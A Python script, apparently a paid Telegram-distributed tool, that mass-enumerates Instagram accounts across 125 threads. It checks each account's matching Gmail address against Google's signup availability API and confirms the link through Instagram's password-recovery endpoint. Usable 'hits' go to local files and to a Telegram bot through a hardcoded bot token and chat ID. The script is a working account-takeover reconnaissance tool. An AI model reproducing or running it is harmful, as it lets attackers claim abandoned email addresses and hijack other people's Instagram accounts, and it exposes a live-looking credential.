'''

import requests
import os
from datetime import datetime
from time import sleep

try:
    from colorama import Fore, Style, init
except:
    os.system('pip install colorama')
    from colorama import Fore, Style, init

init(autoreset=True)

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

clear()
print(f"{Fore.CYAN}{Style.BRIGHT}🪐 BUNNY PAID ACCESS SYSTEM\n")

ID = input(f"{Fore.YELLOW}Enter your Telegram User ID: {Fore.RESET}").strip()

try:
    response = requests.get("https://raw.githubusercontent.com/permaxolds/Paid.user/main/P_users")
    response.raise_for_status()
    valid_lines = response.text.splitlines()
except requests.RequestException:
    print(f"{Fore.RED}⚠️ Failed to check access. Check your internet connection.")
    os._exit(1)

access_granted = False

for line in valid_lines:
    try:
        user_id_part, date_part = line.split(',', 1)
        user_id_part = user_id_part.strip()
        date_time_str = date_part.strip()  # e.g., '2025-08-11 : 22:22'

        if ID == user_id_part:
            expiry_datetime = datetime.strptime(date_time_str, "%Y-%m-%d : %H:%M")
            current_datetime = datetime.now()

            if current_datetime <= expiry_datetime:
                print(f"{Fore.GREEN}✅ Access Granted! Welcome Premium User ✨")
                access_granted = True
            else:
                print(f"{Fore.RED}❌ Your subscription expired on {expiry_datetime.strftime('%Y-%m-%d %H:%M')}.")
            break
    except Exception as e:
        pass  # silently skip any error

if not access_granted:
    print(f"{Fore.RED}❌ Access Denied. Contact @YourSupport for paid access.")
    sleep(2)
    os._exit(0)

print(f"{Fore.CYAN}\n🚀 Loading your premium tool... Please wait.\n")
sleep(1)


'''


# ========================
# YOUR PAID TOOL BELOW
# ========================
# print(f"{Fore.GREEN}✨ Paid tool is now running. Enjoy!")
import os
try:import cfonts;from cfonts import render
except:os.system("pip install python-cfonts")
try:import requests
except:os.system("pip install requests")
try:from bs4 import BeautifulSoup
except:os.system("pip install bs4")
try:import json,re,os,sys
except:os.system("pip install json")
try:from datetime import datetime
except:os.system("pip install re")
try:from user_agent import generate_user_agent
except:os.system("pip install user_agent")
try:from user_agent import generate_user_agent as ggb
except:os.system("pip install json")
try:from rich.console import Console
except:os.system("pip install rich")
try:from rich.panel import Panel
except:os.system("pip install threading")
try:import threading,webbrowser
except:os.system("pip install random")
try:import random
except:os.system("pip install hashlib")
try:import hashlib
except:os.system("pip install uuid")
try:import uuid
except:os.system("pip install time")
try:from colorama import Fore, Style
except:os.system("pip install colorama")
import sys
import os, sys, subprocess, importlib.util, time
from requests import post as pp
from random import choice as cc
from random import randrange as rr

import random
import time
import cfonts

def A():
    return random.choice(["cyan", "blue", "green", "yellow", "magenta", "red", "white"])

def get_color_combo():
    return random.sample(["cyan", "blue", "green", "yellow", "magenta", "red", "white"], k=3)

def B(C, D=0.05):
    for E in C:
        print(E, end='', flush=True)
        time.sleep(D)
    print()

def F():
    fonts = ['block', 'chrome', 'huge', 'simple', 'shade', 'tiny', '3d']
    selected_font = random.choice(fonts)
    selected_colors = get_color_combo()

    banner = cfonts.render(
        "BIZZ VIP",
        font=selected_font,
        colors=selected_colors,
        align='left',
        space=False
    )
    print(banner)

# Run it
F()
B("🔥 Welcome to BIZZ VIP Tool - Powered by perma 🔥", 0.03)
def H():
    I = f"""
"""
    for J in I.split("\n"):
        print(" " * 40 + J)

F()
H()

total = 0
hits = 0
badinsta = 0
bademail = 0
goodig = 0
b = random.randint(5,208)
bo = f'\x1b[38;5;{b}m'
import random
import time
def rainbow_line(length=60, delay=0):
    colors = [196, 202, 226, 46, 21, 93, 201]  # red to violet
    for i in range(length):
        color = colors[i % len(colors)]
        print(f"\x1b[38;5;{color}m━", end='', flush=True)
        if delay > 0:
            time.sleep(delay)
    print("\x1b[0m")  # Reset color

# Usage Example
rainbow_line()

# Inputs after the rainbow line
# Token = input("𝐓𝐨𝐤𝐞𝐧:: ")
# rainbow_line()
# ID = input("𝐈𝐃:: ")



ID = ("5913700036")
Token = ("7809066692:AAGeDTV6NyPTOMdJcozyJiWAJp_G__SZvow")



def pppp():
    global badinsta,hits,bademail,goodig
    b = random.randint(5,208)
    bo = f'\x1b[38;5;{b}m'
    os.system('cls' if os.name == 'nt' else 'clear')
    output = (f"\n"
              f"𝗛𝗜𝗧𝗦:[{hits}]\n"
              f":𝗕𝗔𝗗 𝗜𝗡𝗦𝗧𝗔[{badinsta}]\n"
              f"𝗕𝗔𝗗 𝗘𝗠𝗔𝗜𝗟 :[{bademail}]\n"
              f"𝗚𝗢𝗢𝗗 𝗜𝗡𝗦𝗧𝗔:[{goodig}]\n"
              f"\n\n")
    sys.stdout.write(output)
    sys.stdout.flush()
yy = 'azertyuiopmlkjhgfdsqwxcvbn'
def tll():
    try:
        n1 = ''.join(cc(yy) for i in range(rr(6, 9)))
        n2 = ''.join(cc(yy) for i in range(rr(3, 9)))
        host = ''.join(cc(yy) for i in range(rr(15, 30)))
        he3 = {
            "accept": "*/*",
            "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "google-accounts-xsrf": "1",
            'user-agent': str(ggb()),
        }
        res1 = requests.get(
            'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
            headers=he3
        )
        tok = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text).group(2)
        cookies = {
            '__Host-GAPS': host
        }
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn',
            'user-agent': ggb(),
        }
        data = {
            'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
        }
        response = requests.post(
            'https://accounts.google.com/_/signup/validatepersonaldetails',
            cookies=cookies,
            headers=headers,
            data=data,
        )
        tl = str(response.text).split('",null,"')[1].split('"')[0]
        host = response.cookies.get_dict()['__Host-GAPS']
        with open('tl.txt', 'w',encoding='utf-8') as f:
            f.write(f'{tl}//{host}\n')
    except Exception as e:
        print(e)
        tll()
tll()

def rest(user):
  try:
    headers = {
    'X-Pigeon-Session-Id': '50cc6861-7036-43b4-802e-fb4282799c60',
    'X-Pigeon-Rawclienttime': '1700251574.982',
    'X-IG-Connection-Speed': '-1kbps',
    'X-IG-Bandwidth-Speed-KBPS': '-1.000',
    'X-IG-Bandwidth-TotalBytes-B': '0',
    'X-IG-Bandwidth-TotalTime-MS': '0',
    'X-Bloks-Version-Id': 'c80c5fb30dfae9e273e4009f03b18280bb343b0862d663f31a3c63f13a9f31c0',
    'X-IG-Connection-Type': 'WIFI',
    'X-IG-Capabilities': '3brTvw==',
    'X-IG-App-ID': '567067343352427',
    'User-Agent': 'Instagram 100.0.0.17.129 Android (29/10; 420dpi; 1080x2129; samsung; SM-M205F; m20lte; exynos7904; en_GB; 161478664)',
    'Accept-Language': 'en-GB, en-US',
    'Cookie': 'mid=ZVfGvgABAAGoQqa7AY3mgoYBV1nP; csrftoken=9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'Accept-Encoding': 'gzip, deflate',
    'Host': 'i.instagram.com',
    'X-FB-HTTP-Engine': 'Liger',
    'Connection': 'keep-alive',
    'Content-Length': '356',
}
    data = {
    'signed_body': '0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.{"_csrftoken":"9y3N5kLqzialQA7z96AMiyAKLMBWpqVj","adid":"0dfaf820-2748-4634-9365-c3d8c8011256","guid":"1f784431-2663-4db9-b624-86bd9ce1d084","device_id":"android-b93ddb37e983481c","query":"'+user+'"}',
    'ig_sig_key_version': '4',
  }
    response = requests.post('https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/',headers=headers,data=data,).json()
    r=response['email']
  except:
    r='no REST !'
  return r

def date(Id):
    try:
        uid = int(Id)
        if 1 < uid < 1279000:
            return 2010
        elif 1279001 <= uid < 17750000:
            return 2011
        elif 17750001 <= uid < 279760000:
            return 2012
        elif 279760001 <= uid < 900990000:
            return 2013
        elif 900990001 <= uid < 1629010000:
            return 2014
        elif 1900000000 <= uid < 2500000000:
            return 2015
        elif 2500000000 <= uid < 3713668786:
            return 2016
        elif 3713668786 <= uid < 5699785217:
            return 2017
        elif 5699785217 <= uid < 8507940634:
            return 2018
        elif 8507940634 <= uid < 21254029834:
            return 2019
        else:
            return "2020-2023"
    except Exception:
        return 'hhhh'

def InfoAcc(username, gg):
    global total

    rr= infoinsta.get(username,{})

    Id = rr.get('pk', None)
    full_name = rr.get('full_name', None)
    fows = rr.get('follower_count', None)
    fowg = rr.get('following_count', None)
    pp = rr.get('media_count', None)
    isPraise = rr.get('is_private', None)
    bio = rr.get('biography', None)
    is_verified = rr.get('is_verified', None)
    bizz = rr.get('is_business', None)
    try:
        if (fows and pp):
            if (int(fows) >= 10 and int(pp) >= 2):
                meta = True
            else:
                meta = False
        else:
            meta = False
    except:
        meta=False


    total += 1
    ss = f'''
                 𓆩𝗬𝗢𝗨 𝗚𝗢𝗧 𝗛𝗜𝗧𓆪
 つ ◕_◕ ༽つ▬▬▬▬▬▬▬▬▬▬༼ つ ◕_◕ ༽つ

𝗡𝗔𝗠𝗘        : ﴾ {full_name} ﴿
𝗨𝗦𝗘𝗥𝗡𝗔𝗠𝗘    : ﴾ @{username} ﴿
𝗘𝗠𝗔𝗜𝗟       : ﴾ {username}@gmail.com ﴿
𝗥𝗘𝗦𝗘𝗧       : ﴾ {rest(username)} ﴿
𝗙𝗢𝗟𝗟𝗢𝗪𝗘𝗥𝗦   : ﴾ {fows} ﴿
𝗙𝗢𝗟𝗟𝗢𝗪𝗜𝗡𝗚   : ﴾ {fowg} ﴿
𝗣𝗢𝗦𝗧𝗦       : ﴾ {pp} ﴿
𝗕𝗜𝗢       : ﴾ {bio} ﴿
𝗜𝗗    : ﴾ {Id} ﴿
𝗬𝗘𝗔𝗥        : ﴾ {date(Id)} ﴿
𝗠𝗘𝗧𝗔   : ﴾ {meta} ﴿
𝗕𝗜𝗭𝗭 𝗠𝗘𝗧𝗔    : ﴾ {bizz} ﴿
𝗟𝗜𝗡𝗞  : https://www.instagram.com/{username}

  つ ◕_◕ ༽つ[ █▓▒▒░░░Perma░░░▒▒▓█ @permapy ] つ ◕_◕ ༽つ
'''
    with open("100-500 Followers.txt" if 100 <= fows < 500 else "500+ Followers.txt" if fows >= 500 else "0-100 Followers.txt", "a", encoding='utf-8') as file:
        file.write(ss+"\n")
    try:
        try:
            requests.get(f"https://api.telegram.org/bot{Token}/sendMessage?chat_id={ID}&text={ss}")
        except Exception as e:
            print(f"  h ")
    except:
        print(f"  h ")

def Gmail(email):
    global bademail, hits
    try:
        if '@' in email:
            email = str(email).split('@')[0]

        try:
            o = open('tl.txt', 'r').read().splitlines()[0]
        except:
            o = open('tl.txt', 'r').read().splitlines()[0]

        tl, host = o.split('//')

        cookies = {
        '__Host-GAPS': host
    }
        headers = {
        'authority': 'accounts.google.com',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'google-accounts-xsrf': '1',
        'origin': 'https://accounts.google.com',
        'referer': 'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL='+tl,
        'user-agent': ggb(),
    }
        params = {
        'TL': tl,
    }
        data = 'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A'+tl+'%22%2C%22'+email+'%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'
        response = pp(
            'https://accounts.google.com/_/signup/usernameavailability',
            params=params,
            cookies=cookies,
            headers=headers,
            data=data,
        )
        if '"gf.uar",1' in str(response.text):
            hits += 1
            pppp()
            if '@' not in email:
                ok = email + '@gmail.com'
                username, gg = ok.split('@')
                InfoAcc(username, gg)
            else:
                username, gg = email.split('@')
                InfoAcc(username, gg)
        else:
          bademail+=1
          pppp()
    except:''


def format_number(value):
    value = float(value)
    if value >= 1000000:
        return f"{value / 1000000:.1f}m"
    elif value >= 1000:
        return f"{value / 1000:.1f}k"
    return str(int(value))

def check_on(email):
    global goodig, badinsta
    ua = generate_user_agent()
    dev = 'android-'
    device_id = dev + hashlib.md5(str(uuid.uuid4()).encode()).hexdigest()[:16]
    uui = str(uuid.uuid4())
    headers = {
        'User-Agent': ua,
        'Cookie': 'mid=ZVfGvgABAAGoQqa7AY3mgoYBV1nP; csrftoken=9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
    }
    data = {
        'signed_body': '0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.' + json.dumps({
            '_csrftoken': '9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
            'adid': uui,
            'guid': uui,
            'device_id': device_id,
            'query': email
        }),
        'ig_sig_key_version': '4',
    }
    response = requests.post('https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/', headers=headers, data=data).text

    if email in response:
        Gmail(email)


        goodig += 1
        pppp()
    else:
        badinsta += 1
        pppp()



infoinsta = {}
ids=[]
def rand_ids(bbk,Ido):
  Id= str(random.randrange(bbk, Ido))
  if Id not in ids:
    ids.append(Id)
    return Id
  else:
    rand_ids(bbk,Ido)
def uuu():
 while True:
  try:

    domain='@gmail.com'
    bbk = 2500000000
    Ido = 21254029834
    while True:
      rnd=str(random.randint(150, 999))
      user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      Id = rand_ids(bbk,Ido)
      lsd=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))
      headers = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': user_agent,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': lsd,
}
      data = {
    'lsd': lsd,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(Id)+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}

      response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
      username = response.json().get('data', {}).get('user', {}).get('username')
      infoinsta[username] = response.json().get('data', {}).get('user', {})
      rr = infoinsta.get(username,{})
      fows = rr.get('follower_count', None)
      if fows >= 30:
              email = username + domain
              check_on(email)

  except Exception as e:''


threads = []
def printing():

    for i in range(125):
        t = threading.Thread(target=uuu)
        t.start()
        threads.append(t)

    for t in threads:
        t.join()
printing()